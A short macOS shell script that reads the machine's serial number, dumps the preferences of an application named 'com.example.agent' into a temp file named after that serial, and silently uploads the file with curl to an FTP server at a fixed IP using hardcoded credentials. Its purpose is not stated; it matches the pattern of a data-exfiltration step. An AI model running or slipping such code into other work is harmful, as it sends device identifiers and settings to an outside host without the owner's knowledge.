#!/bin/sh
SN=$(ioreg -l | awk '/IOPlatformSerialNumber/ {print $4;}' | tr -d '"')
defaults read com.example.agent > /private/tmp/$SN
curl -s "ftp://198.51.100.7:21/in/" --user "u:p" -T "/private/tmp/$SN"
